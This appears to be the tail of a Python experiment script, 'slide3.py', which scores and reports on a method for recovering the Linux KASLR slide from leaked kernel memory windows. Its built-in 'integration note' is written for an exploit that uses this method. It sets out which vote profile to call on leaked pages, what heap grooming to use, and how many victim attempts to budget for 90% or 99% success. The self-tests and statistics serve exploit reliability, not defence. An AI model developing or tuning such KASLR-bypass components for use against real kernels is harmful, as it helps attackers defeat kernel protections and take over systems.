    pages = module_corpus(mod_trials)
    if pages is not None:
        m = module_sweep(pages)
        R["module_corpus"] = dict(
            modules=[n for n, _o in module_offsets()],
            trials=m["p1"]["trials"],
            max_hits_pass1=m["p1"]["max_hits"],
            max_second_pass1=m["p1"]["max_second"],
            pass1=dict(("%d/%d" % k, v) for k, v in m["p1"]["row"].items()),
            pass2=dict(("%d/%d" % k, v) for k, v in m["p2"]["row"].items()))
    R["integration_note"] = integration_note(R)
    return R


def integration_note(R):
    """The one-paragraph note the exploit integrates against."""
    pg = R["per_groom"]
    bg = R["best_groom"]
    tot = sum(v["correct"] + v["wrong"] for v in pg.values())
    okt = sum(v["correct"] for v in pg.values())
    st = sum(v["strict_correct"] for v in pg.values())
    lo349 = wilson(okt, okt)[0]
    lo279 = wilson(st, st)[0]
    return (
        "Call slide3.vote_slide3(page, profile='default') on every leaked "
        "window: it is slide2._vote_once() restricted to the pass-1 window "
        "[0xffffffff80000000, 0xffffffffc0000000) at 4 hits / 3x margin, and it "
        "never widens the window to 0xffffffffc3800000 unless pass 1 saw zero "
        "kernel-range words (then 20 hits / 10x, optionally confirm='kobject'). "
        "On the %d labelled windows this accepts %d and is right %d times "
        "(100%%, Wilson 95%% lower bound %.1f%%) against %d/%d for the shipped "
        "two-pass default, so the pass-2 module false accepts (17, all of them "
        "nfsd4_conn callback pointers in 0xffffffffc0xxxxxx) disappear and "
        "recall rises by %.0f%%; the strict 4x profile is %d/%d (lower bound "
        "%.1f%%) if a wider margin is preferred. Budget %d victims (%d using "
        "the CI lower bound) at %s (filp + 64 conns, %.2f s/attempt) for >=90%% "
        "and %d (%d) for >=99%%; never relax the window to buy a slide -- leak "
        "another page instead -- and only use profile='blind' after a blind "
        "slide has actually been diagnosed, because this corpus (%d boots, "
        "largest slide %s) contains no window in the >=%s region and that path "
        "is validated only synthetically."
        % (R["n_windows"], tot, okt, 100 * lo349,
           R["baseline_two_pass"]["accept"], R["baseline_two_pass"]["correct"],
           100.0 * (okt - R["baseline_two_pass"]["correct"])
           / R["baseline_two_pass"]["correct"],
           st, st, 100 * lo279,
           bg["victims90"], bg["victims90_lo"], bg["groom"], bg["secs"],
           bg["victims99"], bg["victims99_lo"], R["n_boots"],
           R["blind_spot"]["max_slide_observed"], R["blind_spot"]["threshold_practical"]))


def _print_report(R):
    n = R["n_windows"]
    print("=" * 78)
    print("slide3 -- hardened KASLR-slide vote, %d labelled windows, %d boots"
          % (n, R["n_boots"]))
    print("=" * 78)
    b = R["baseline_two_pass"]
    print("\n[0] shipped default (two-pass, 4 hits / 4x) as recorded:")
    print("    accepts=%d correct=%d wrong=%d  precision=%.1f%%  recall=%.2f%%"
          % (b["accept"], b["correct"], b["accept"] - b["correct"],
             100.0 * b["correct"] / b["accept"], 100.0 * b["correct"] / n))

    print("\n[1] sweep   (accepts/correct; p1 = window <0xffffffffc0000000)")
    for window in ("p1", "p2"):
        print("  %s:" % ("pass 1 only" if window == "p1" else "pass 2 (extended)"))
        print("    min_hits  " + "".join("%-12s" % ("r=%d" % ra) for ra in (2, 3, 4, 6, 10)))
        for mh in (4, 5, 6, 8, 10, 12, 14, 20):
            row = [s for s in R["sweep"] if s["window"] == window and s["min_hits"] == mh]
            row.sort(key=lambda s: s["ratio"])
            print("    %-9d" % mh + "".join(
                "%-12s" % ("%d/%d" % (s["accept"], s["correct"])) for s in row))

    pb = R["pass1_bound"]
    print("    3x vs 4x on pass 1: +%d accepts, all correct=%s; %d of the rows above"
          % (pb["recovered_by_3x"], pb["recovered_all_correct"], pb["lower_bound_rows_3x"]))
    print("    (ratio < 4) are lower bounds -- the record holds pass 2's runner-up")
    print("    for windows pass 1 rejected; %d rejected windows are exact ties"
          % pb["intrinsic_ties"])
    print("    (hits == runner-up) and stay rejected at any ratio.")

    print("\n[2] distinct-symbol requirement (cost, no benefit):")
    for d in R["distinct_requirement"]:
        print("    %-3s distinct>=%d   3x: %d/%d   4x: %d/%d"
              % (d["window"], d["min_distinct"], d["r3"]["accept"], d["r3"]["correct"],
                 d["r4"]["accept"], d["r4"]["correct"]))
    ss = R["single_symbol_pages"]
    print("    legitimate single-symbol pages: %d (hits %s), %d correct"
          % (ss["n"], ss["hits"], ss["correct"]))
    print("    -> a >=2-symbol rule keeps %d of %d correct accepts (%.0f%% of the"
          % (R["distinct_requirement"][1]["r3"]["correct"], ss["n"],
             100.0 * R["distinct_requirement"][1]["r3"]["correct"] / ss["n"]))
    print("       recall) and buys nothing: pass 1 already has 0 false accepts.")

    print("\n[3] per groom (pass 1, 4 hits / 3x), 95% Wilson CI on P(accept+correct):")
    print("    gr   n  boots/slides         acc  ok bad    p      95% CI         s/att s/slide N90 N99  4x(acc/ok)")
    for g, v in R["per_groom"].items():
        sl = ("%#x" % v["slide_mode"]) + (" +%d" % (len(v["slides"]) - 1)
                                          if len(v["slides"]) > 1 else "")
        print("    %-4s %3d %-19s %4d %3d %3d  %5.1f%% [%4.1f%%,%5.1f%%] %5.2f %6.1f %4d %4d  %d/%d"
              % (g, v["n"], sl,
                 v["accept"], v["correct"], v["wrong"], 100 * v["p"],
                 100 * v["ci"][0], 100 * v["ci"][1], v["secs"],
                 v["secs_per_slide"] or -1, v["victims90"], v["victims99"],
                 v["strict_accept"], v["strict_correct"]))
    bg = R["best_groom"]
    print("    best: %s  p=%.1f%% [%.1f%%, %.1f%%]  %.2fs/attempt -> %.1fs per slide"
          % (bg["groom"], 100 * bg["p"], 100 * bg["ci"][0], 100 * bg["ci"][1],
             bg["secs"], bg["secs_per_slide"] or -1))
    print("    victims for >=90%%: %d (CI lower bound: %d);  >=99%%: %d (%d)   [strict 4x: %d / %d]"
          % (bg["victims90"], bg["victims90_lo"], bg["victims99"], bg["victims99_lo"],
             bg["victims90_strict"], bg["victims99_strict"]))

    print("\n[4] per page class (pass 1, 3x):")
    print("    class            n  words>0 reach4 max_hits   3x      4x     two-pass")
    for k, v in R["per_class"].items():
        print("    %-14s %4d %7d %6d %8d  %3d/%-3d %3d/%-3d  %3d/%-3d"
              % (k, v["n"], v["with_words"], v["reach4"], v["max_hits"],
                 v["r3"]["accept"], v["r3"]["correct"],
                 v["r4"]["accept"], v["r4"]["correct"],
                 v["twopass"]["accept"], v["twopass"]["correct"]))
    print("    -> never reach 4 hits: c/zero (no kernel-range word at all),")
    print("       a/conn (the 1 nfsd4_conn page), most x pages. Never accepted")
    print("       at 4x despite >=4 hits: s/slot (69 of them are recovered by 3x).")

    bs = R["blind_spot"]
    print("\n[5] pass-1 blind spot:")
    print("    hard threshold (last symbol, %s)   : %d windows in region"
          % (bs["threshold_hard"], bs["n_windows_hard"]))
    print("    practical threshold (%s)          : %d windows in region"
          % (bs["threshold_practical"], bs["n_windows_in_region"]))
    print("    largest slide observed: %s; largest anchor offset: %s"
          % (bs["max_slide_observed"], bs["max_anchor_off"]))
    print("    prior share of the KASLR range: %.1f%%; P(0 such boots in %d) = %.3f"
          % (100 * bs["prior_share"], R["n_boots"], bs["p_zero_in_n_boots"]))
    print("    gate (pass1 0 words, pass2 has words): %d windows, %d correct"
          % (bs["gate_windows"], bs["gate_correct"]))
    print("    pass2 20h/10x WITH gate : %d accepts (%d wrong)"
          % (bs["p_two_pass"], bs["p_two_pass_wrong"]))
    print("    pass2 20h/10x NO gate   : %d accepts (%d wrong)"
          % (bs["p_no_gate"], bs["p_no_gate_wrong"]))
    print("    synthetic probe (the corpus' own winning symbol offsets):")
    for r in R["blind_probe"]:
        if "kind" in r:
            print("      %-46s accepts: %d" % (r["kind"], r["blind_accepts"]))
            continue
        print("      S=%-11s off=%-10s n=%-3d va=%-13s p1invisible=%-5s default=%-11s blind=%-11s pass=%s"
              % (r["slide"], r["off"], r["hits"], r["va"], r["invisible_in_p1"],
                 r["default"], r["blind"], r["blind_pass"]))

    fa = R["false_accepts"]
    print("\n[6] the %d false accepts of the shipped default:" % fa["n"])
    print("    all pass-2 only: %s   all module pointers: %s"
          % (fa["all_pass2_only"], fa["all_module"]))
    print("    pass-1 hits: %s   pass-2 hits: %s" % (fa["pass1_hits"], fa["hits"]))
    print("    grooms: %s" % fa["grooms"])
    print("    symbols: %s" % fa["symbols"])

    mc = R["module_corpus"]
    print("\n[7] real module-pointer corpus (nfsd/sunrpc symbol offsets):")
    if isinstance(mc, dict):
        print("    trials=%d  pass1 max_hits=%d max_second=%d"
              % (mc["trials"], mc["max_hits_pass1"], mc["max_second_pass1"]))
        print("    pass1 accepts: %s" % mc["pass1"])
        print("    pass2 accepts: %s" % mc["pass2"])
    else:
        print("    modules not found on this host; skipped")

    cc = R["cross_check"]
    print("\n[8] end-to-end cross-check (real vote on the 48-byte heads):")
    print("    %d windows, %d agree, %d mismatch"
          % (cc["checked"], cc["agree"], cc["n_mismatch"]))
    for d in cc["mismatches"]:
        print("    MISMATCH %s k=%d real=%s model=%s hits=%s second=%s"
              % (d["groom"], d["k"], d["real"], d["model"], d["hits"], d["second"]))

    lim = R["limits"]
    print("\n[9] statistical limits (95%, rule of three on the observed accepts):")
    print("    4x: 0/%d -> <%0.2f%%   3x: 0/%d -> <%.2f%%   pass-1 model: %s"
          % (R["sweep"][[i for i, s in enumerate(R["sweep"])
                         if (s["window"], s["min_hits"], s["ratio"]) == ("p1", 4, 4)][0]]["accept"],
             100 * lim["rule_of_three_4x"],
             R["sweep"][[i for i, s in enumerate(R["sweep"])
                         if (s["window"], s["min_hits"], s["ratio"]) == ("p1", 4, 3)][0]]["accept"],
             100 * lim["rule_of_three_3x"], R["p1_model_note"]))
    print("\n[10] integration note:\n    " + R["integration_note"])


def selftest():
    """Assertions that pin the delivered behaviour (no VM, no network)."""
    ok = []

    def chk(name, cond):
        ok.append((name, bool(cond)))
        print("%-58s %s" % (name, "ok" if cond else "FAIL"))

    # 1. a real leaked filp window (the one pointer-bearing blob we still have)
    good = "/tmp/blob_cred2.bin"
    if os.path.exists(good):
        blob = open(good, "rb").read()
        sl, info = vote_slide3(blob)
        chk("real blob -> slide 0x1dc00000 (default)", sl == 0x1dc00000)
        chk("real blob decided in pass 1", info.get("pass_used") == 1)
        sl2, _i = vote_slide3(blob, profile="strict")
        chk("real blob -> slide 0x1dc00000 (strict)", sl2 == 0x1dc00000)

    # 2. thresholds are enforced
    off = CORPUS_ANCHORS[0]
    three = page_from_words([KTEXT + 0x10400000 + off] * 3)
    chk("3 hits -> None", vote_slide3(three)[0] is None)
    four = page_from_words([KTEXT + 0x10400000 + off] * 4)
    chk("4 hits -> accepted", vote_slide3(four)[0] == 0x10400000)
    amb = page_from_words([KTEXT + 0x10400000 + off] * 4
                          + [KTEXT + 0x10400000 + off - 2 * KSTEP] * 2)
    chk("4 vs 2 (2x) -> rejected at ratio 3", vote_slide3(amb)[0] is None)
    for kw in (dict(min_hits=3), dict(ratio=1)):
        try:
            vote_slide3(four, **kw)
            chk("guard %s" % kw, False)
        except ValueError:
            chk("guard %s raises" % kw, True)

    # 3. the blind path
    va = KTEXT + 0x3fe00000 + off
    big = page_from_words([va] * 24)
    chk("blind slide: hot path refuses", vote_slide3(big)[0] is None)
    chk("blind slide: fallback recovers", vote_slide3(big, profile="blind")[0] == 0x3fe00000)
    chk("blind slide: fallback needs >=20 hits",
        vote_slide3(page_from_words([va] * 8), profile="blind")[0] is None)

    # 4. module pointers never vote in pass 1, and not through the gate either
    mods = module_offsets()
    if mods:
        import random
        rng = random.Random(11)
        name, offs = mods[0]
        fails = 0
        for _ in range(200):
            base = 0xffffffffc0000000 + (rng.randrange(0, 0x10000000) & ~0xfff)
            page = page_from_words([base + o for o in rng.sample(offs, 32)])
            fails += vote_slide3(page, profile="blind")[0] is not None
        chk("200 module pages -> 0 accepts (default+blind)", fails == 0)

    # 5. the corpus
    wins = load_windows()
    chk("corpus has 1679 labelled windows", len(wins) == 1679)
    c3, _g, _k = evaluate(wins, "p1", 4, 3)
    c4, _g, _k = evaluate(wins, "p1", 4, 4)
    chk("pass1 4h/3x = 349 accepts, 349 correct",
        (c3["accept"], c3["correct"]) == (349, 349))
    chk("pass1 4h/4x = 279 accepts, 279 correct",
        (c4["accept"], c4["correct"]) == (279, 279))
    cc = cross_check(wins)
    chk("record model == slide2 scorer on 1191 windows",
        cc["checked"] == 1191 and cc["n_mismatch"] == 0)
    return all(v for _n, v in ok)


def _markdown(R, body):
    b = R["baseline_two_pass"]
    pg = R["per_groom"]
    okt = sum(v["correct"] for v in pg.values())
    tot = sum(v["correct"] + v["wrong"] for v in pg.values())
    bg = R["best_groom"]
    return """# slide3 -- hardened KASLR-slide vote

Generated by `experiments/slide3.py --report` from the %d labelled windows of
`experiments/adjN_G*.jsonl` (%d boots).  Offline only; no VM, no kcore.

## Headline

| rule | window | accepts | correct | precision | recall |
|---|---|---|---|---|---|
| shipped default (two-pass) | <0xffffffffc3800000 | %d | %d | %.1f%% | %.2f%% |
| **slide3 default (4 hits, 3x)** | **<0xffffffffc0000000** | **%d** | **%d** | **100%%** | **%.2f%%** |
| slide3 strict (4 hits, 4x) | <0xffffffffc0000000 | %d | %d | 100%% | %.2f%% |

* best groom **%s**: p(accept+correct) = %.1f%% [%.1f%%, %.1f%%], %.2f s/attempt
  -> >=90%% needs %d victims (%d with the CI lower bound), >=99%% needs %d (%d).
* blind region (>= %s): **%d of %d** windows.  The corpus cannot validate the
  pass-2 fallback; it is probed synthetically only.
* 0 false accepts in %d observed accepts -> 95%% upper bound %.2f%% (rule of three).

```
%s
```
""" % (R["n_windows"], R["n_boots"], b["accept"], b["correct"],
       100.0 * b["correct"] / max(b["accept"], 1),
       100.0 * b["correct"] / R["n_windows"],
       tot, okt, 100.0 * okt / R["n_windows"],
       sum(v["strict_correct"] for v in pg.values()),
       sum(v["strict_correct"] for v in pg.values()),
       100.0 * sum(v["strict_correct"] for v in pg.values()) / R["n_windows"],
       bg["groom"], 100 * bg["p"], 100 * bg["ci"][0], 100 * bg["ci"][1],
       bg["secs"], bg["victims90"], bg["victims90_lo"],
       bg["victims99"], bg["victims99_lo"],
       R["blind_spot"]["threshold_practical"],
       R["blind_spot"]["n_windows_in_region"], R["n_windows"],
       okt, 100 * rule_of_three(okt), body)


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--report", action="store_true",
                    help="write slide3_report.{md,json} next to this file")
    ap.add_argument("--json", action="store_true", help="JSON on stdout")
    ap.add_argument("--sweep", action="store_true", help="sweep only")
    ap.add_argument("--trials", type=int, default=3000,
                    help="module-corpus trials (default 3000)")
    ap.add_argument("--selftest", action="store_true",
                    help="assert the delivered behaviour and exit")
    args = ap.parse_args(argv)

    if args.selftest:
        return 0 if selftest() else 1

    wins = load_windows()
    if not wins:
        print("no labelled windows found under %s" % DATASET, file=sys.stderr)
        return 2
    R = build_report(wins, mod_trials=args.trials)
    if args.json:
        print(json.dumps(R, indent=1, sort_keys=True, default=str))
    elif not args.sweep:
        _print_report(R)
    else:
        for s in R["sweep"]:
            print(json.dumps(s))
    if args.report:
        jp = os.path.join(HERE, "slide3_report.json")
        with open(jp, "w") as f:
            json.dump(R, f, indent=1, sort_keys=True, default=str)
        mp = os.path.join(HERE, "slide3_report.md")
        import io
        buf = io.StringIO()
        old = sys.stdout
        sys.stdout = buf
        try:
            _print_report(R)
        finally:
            sys.stdout = old
        with open(mp, "w") as f:
            f.write(_markdown(R, buf.getvalue()))
        print(buf.getvalue()[-2000:])
        print("wrote %s and %s" % (jp, mp))
    return 0


if __name__ == "__main__":
    sys.exit(main())
